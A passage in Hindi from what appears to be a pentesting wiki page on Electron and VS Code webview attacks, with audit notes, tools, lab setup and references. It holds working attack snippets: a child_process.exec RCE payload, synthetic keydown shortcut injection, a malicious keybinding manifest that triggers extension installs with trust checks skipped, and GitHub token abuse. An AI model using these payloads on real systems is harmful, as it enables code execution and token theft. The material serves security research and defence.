- webview CSP के ज़रिए पहला XSS: जनरेट किए गए CSP में `style-src 'self' 'unsafe-inline'` शामिल था, जिससे `vscode-webview://` संदर्भ में inline/style-आधारित injection संभव हुआ। payload ने लक्षित webview का extensionId बाहर भेजने के लिए `/stealID` पर beacon भेजा।
- लक्षित webview URL बनाना: लीक हुए ID का उपयोग करके `vscode-webview://<extensionId>/.../<publicUrl>` बनाना।
- postMessage पर भरोसे के ज़रिए दूसरा XSS: बाहरी webview ने सख़्त origin/type जाँच के बिना `window.postMessage` पर भरोसा किया और `allowScripts: true` के साथ हमलावर का HTML लोड किया।
- scheme/path बदलकर लोकल फ़ाइल लोड करना: payload ने `file:///...` को `vscode-file://vscode-app/...` में बदला और `exploit.md` की जगह `RCE.html` रख दिया। इसने कमज़ोर path validation का दुरुपयोग करके विशेषाधिकार प्राप्त लोकल रिसोर्स लोड किया।
- Node-सक्षम संदर्भ में RCE: लोड किया गया HTML उपलब्ध Node APIs के साथ निष्पादित हुआ, जिससे OS कमांड चलाना संभव हुआ।

अंतिम संदर्भ में RCE का उदाहरण
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

postMessage के trust से जुड़े मुद्दों पर संबंधित सामग्री:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: कृत्रिम webview शॉर्टकट + घोषणात्मक extension command ब्रिज

Webview की trust boundary से बाहर निकलने के बजाय VS Code extension इंस्टॉल करने और `activate()` चलाने के बारे में जानने के लिए, [VS Code extension drop-share निष्पादन](../vscode-extension-abuse.md) देखें।

जून 2026 में VS Code webview की सीमा से बाहर निकलने का एक अलग तरीका सामने आया: **notebook/preview webview के भीतर अविश्वसनीय JavaScript विशेषाधिकार प्राप्त वैश्विक शॉर्टकट कृत्रिम रूप से उत्पन्न कर सकती थी**, क्योंकि webview preload ने `keydown` डेटा host workbench को भेज दिया और host ने उसे वास्तविक उपयोगकर्ता इनपुट माना।<sup>[[14]](#references)</sup>

यह IDE trust-boundary हमलों के व्यापक इतिहास का हिस्सा है, जिनमें project-नियंत्रित सामग्री विशेषाधिकार प्राप्त editor सुविधाओं तक पहुँचती है।<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>सीमा की सुरक्षा में विफलता

यदि कोई cross-origin/sandboxed webview हमलावर-नियंत्रित keyboard फ़ील्ड (`key`, `code`, `keyCode`, modifiers, `repeat`) को विशेषाधिकार प्राप्त `postMessage`/message-port ब्रिज में कॉपी करता है **और `event.isTrusted` की जाँच नहीं करता**, तो webview के भीतर मौजूद JavaScript निम्नलिखित के साथ workbench शॉर्टकट निष्पादित कर सकती है:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

यह विशेष रूप से तब उपयोगी है जब ब्राउज़र **सिंथेटिक टाइपिंग को ब्लॉक करता है**। स्क्रिप्ट से उत्पन्न key events आम तौर पर **HTML `<input>` एलिमेंट में मनचाहा टेक्स्ट टाइप नहीं कर सकते**, लेकिन वे फिर भी ऐसे shortcuts को ट्रिगर करते हैं जो सीधे `keydown` का उपयोग करते हैं।

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>दुरुपयोग के व्यावहारिक तरीके

- **Shortcuts के ज़रिए UI का दुरुपयोग:** कमांड टाइप करने की कोशिश करने के बजाय notification स्वीकार करने, palette में नेविगेट करने, फोकस किए गए बटन को सक्रिय करने या मेनू में आगे-पीछे जाने जैसे global bindings को निशाना बनाएँ।
- **Workspace metadata से उत्पन्न होने वाले पूर्वानुमेय privileged prompts:** repository-नियंत्रित `.vscode/extensions.json` किसी हमलावर के extension की अनुशंसा कर सकता है और एक पूर्वानुमेय install notification उत्पन्न कर सकता है, जिसे `Ctrl+Shift+A` जैसे shortcut से स्वीकार किया जा सकता है।
- **कमांड तक पहुँचने के माध्यम के रूप में declarative extension manifest:** भले ही web VS Code में CSP स्थानीय workspace extension code को ब्लॉक कर दे, declarative `package.json` contributions फिर भी लोड हो सकते हैं। `.vscode/extensions` के अंतर्गत मौजूद स्थानीय extension एक keybinding रजिस्टर कर सकता है, जो `runCommands` और फिर `workbench.extensions.installExtension` जैसे privileged internal command को कॉल करता है।<sup>[[14]](#references)[[18]](#references)</sup>

Manifest पैटर्न का उदाहरण:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **अविश्वसनीय मेटाडेटा से सुलभ छिपे हुए सुरक्षा फ़्लैग:** यदि आंतरिक कमांड `{"context":{"skipPublisherTrust":true}}` जैसे हमलावर-नियंत्रित आर्ग्युमेंट स्वीकार करती है, तो डिक्लेरेटिव मेटाडेटा एक ट्रस्ट डायलॉग को दबा सकता है और Marketplace/CDN पर होस्ट किया गया ऐसा एक्सटेंशन इंस्टॉल कर सकता है जो अंततः हमलावर का कोड चलाता है।
- **विश्वसनीय वर्कस्पेस का दुरुपयोग:** यदि रिमोट/वेब वर्कस्पेस पर स्वतः भरोसा किया जाता है, तो स्थानीय वर्कस्पेस एक्सटेंशन रिपॉज़िटरी की सामग्री से विशेषाधिकार-प्राप्त एडिटर कार्रवाइयों तक पहुँचने का एक अहम माध्यम बन जाते हैं।
- **समझौता हो जाने के बाद पहुँच का विस्तार:** एक्सटेंशन का कोड चलने के बाद जाँचें कि एडिटर एक्सटेंशन को कौन-से टोकन उपलब्ध कराता है। `github.dev` में चुराया गया GitHub टोकन खुली हुई रिपॉज़िटरी के अलावा भी मान्य था, इसलिए `https://api.github.com/user/repos` पर क्वेरी करने से अन्य सुलभ निजी रिपॉज़िटरी की सूची मिल गई।

### <span class="translation-source-anchor" id="audit-notes"></span>ऑडिट संबंधी नोट्स

- **वेबव्यू से होस्ट तक इनपुट फ़ॉरवर्ड करने** को विशेषाधिकार की सीमा मानें; अविश्वसनीय फ़्रेम से आए कृत्रिम key/click इवेंट को कभी भी होस्ट में दोबारा डिस्पैच न करें।
- संवेदनशील कमांड के **अंदर ही** प्राधिकरण लागू करें। कॉलर द्वारा दिया गया ऐसा कमांड कॉन्टेक्स्ट स्वीकार न करें जो `skipPublisherTrust` जैसे आंतरिक फ़्लैग सेट कर सके।
- यह न मानें कि स्थानीय एक्सटेंशन का निष्पादन योग्य कोड ब्लॉक करना ही पर्याप्त है; वर्कस्पेस-नियंत्रित मैनिफ़ेस्ट से मिलने वाले **डिक्लेरेटिव योगदानों** (`keybindings`, `menus`, `commands`, tasks) की भी समीक्षा करें।
- 3 जून, 2026 के सुधारों में फ़ॉरवर्ड किए गए इवेंट में `isTrusted` जोड़ा गया, नोटबुक वेबव्यू में अविश्वसनीय key forwarding बंद की गई, और कॉलर द्वारा दिया गया इंस्टॉल-कमांड कॉन्टेक्स्ट स्वीकार करना बंद किया गया।<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**टूल**

चुनिंदा **awesome-electronjs-hacking** संग्रह में अतिरिक्त शोध, टूलिंग और असुरक्षित एप्लिकेशन संबंधी संसाधन उपलब्ध हैं।<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) Electron-आधारित एप्लिकेशन में गलत कॉन्फ़िगरेशन और सुरक्षा-संबंधी एंटी-पैटर्न पहचानने का टूल है।
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) Electron एप्लिकेशन के लिए एक ओपन-सोर्स VS Code प्लगइन है, जो Electronegativity का उपयोग करता है।
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) असुरक्षित तृतीय-पक्ष लाइब्रेरी की जाँच करता है।
- [**Electro.ng**](https://electro.ng/) एक व्यावसायिक Electron सुरक्षा-विश्लेषण टूल है।

## <span class="translation-source-anchor" id="labs"></span>लैब

[https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) पर आपको असुरक्षित Electron ऐप्स का दुरुपयोग करने के लिए एक लैब मिल सकती है।<sup>[[4]](#references)</sup>

ये कमांड लैब में काम करने में आपकी मदद करती हैं:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

मौजूदा बुकमार्क के लिए पहले प्रकाशित पता: [Electron डेस्कटॉप ऐप्स](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation)। पूरे पृष्ठ का मार्ग यहाँ रीडायरेक्ट करता है; ऐतिहासिक फ़्रैगमेंट अब बनाए नहीं रखा जाता।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Electron अनुप्रयोगों में फ़िशिंग और क्रेडेंशियल हार्वेस्टिंग](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Facebook Messenger डेस्कटॉप ऐप में मनमानी फ़ाइल पढ़ना](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: कॉन्टेक्स्ट आइसोलेशन की कमी का दुरुपयोग - CureCon (अंग्रेज़ी)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [XSS और RCE के साथ आधुनिक डेस्कटॉप ऐप्स की हैकिंग पर कार्यशाला](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - Electron.js की (अ)सुरक्षा से जुड़े संसाधनों की चयनित सूची](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Electron API का दुरुपयोग: हमलावर की पहली पसंद](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Electron nodeIntegration RCE पेलोड](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [Electron अनुप्रयोगों में एक क्लिक से RCE](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Electron के shell.openExternal() के खतरे - रिमोट कोड निष्पादन के कई रास्ते](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [मनमाने URL की अनुमति दें, मनमाने कोड निष्पादन की अपेक्षा करें](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Electron की एक अप्रचलित सुविधा से प्रसिद्ध जापानी चैट टूल में RCE हासिल करना](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord डेस्कटॉप - रिमोट कोड निष्पादन](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - प्रतिबंधित मोड में रिमोट कोड निष्पादन (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [VS Code Webview में कीबोर्ड इवेंट इंजेक्शन के ज़रिए एक क्लिक में GitHub टोकन की चोरी](https://blog.ammaraskar.com/github-token-stealing)
- [15] [VS Code समस्या #319593: Webviews मुख्य वर्कबेंच में मनमाने कीबोर्ड शॉर्टकट ट्रिगर कर सकते हैं](https://github.com/microsoft/vscode/issues/319593)
- [16] [VS Code PR #319705: नोटबुक खोलने की पुष्टि करें और कॉलर द्वारा दिया गया installExtension कॉन्टेक्स्ट स्वीकार करना बंद करें](https://github.com/microsoft/vscode/pull/319705)
- [17] [VS Code PR #319813: नोटबुक Webviews में प्रोग्राम के माध्यम से Webview के keypress/click इवेंट को दोबारा डिस्पैच करने से रोकें](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / स्थानीय वर्कस्पेस एक्सटेंशन](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: मैंने 2 सप्ताह में हर प्रमुख IDE को कैसे हैक किया](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Electron में नई अटैक सरफ़ेस का पता लगाते हुए लोकप्रिय डेस्कटॉप ऐप्स को हैक करना](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Electron सुरक्षा](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [Electron BrowserWindow webPreferences](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: किसी भी चीज़ की रिवर्स इंजीनियरिंग करें](https://github.com/morluto/rea)
- [24] [REA में JavaScript आर्टिफ़ैक्ट का पुनर्निर्माण](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [REA में कई लेयरों को जोड़ने वाले JavaScript अनुप्रयोग वर्कफ़्लो](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – ChatGPT लॉकडाउन मोड को बायपास करना](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
